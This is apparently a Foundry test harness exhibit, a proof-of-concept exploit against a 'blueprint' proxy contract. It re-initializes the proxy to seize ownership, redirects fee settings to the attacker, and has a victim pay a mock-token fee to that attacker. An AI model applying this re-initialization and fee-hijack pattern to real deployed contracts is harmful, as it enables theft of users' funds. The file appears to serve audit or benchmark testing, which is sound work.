// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L02b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        // Step 1: attempt to re-initialize the already-initialized proxy
        bool ok = _bypass(
            "reinitializeBlueprint",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );
        assertTrue(ok, "re-initialization did not succeed");

        // If re-init succeeded, attacker should now be owner
        assertEq(blueprint.owner(), attacker, "re-init did not capture ownership");

        // Register parties for harness measurement before funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Step 2: hijack fee configuration as new owner
        _hijackConfig(attacker);

        // Step 3: victim pays the attacker-controlled fee
        _victimPays(victim);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive fee");
    }

    function _hijackConfig(address attacker) private {
        vm.startPrank(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(attacker);
        vm.stopPrank();
    }

    function _victimPays(address victim) private {
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );
    }
}
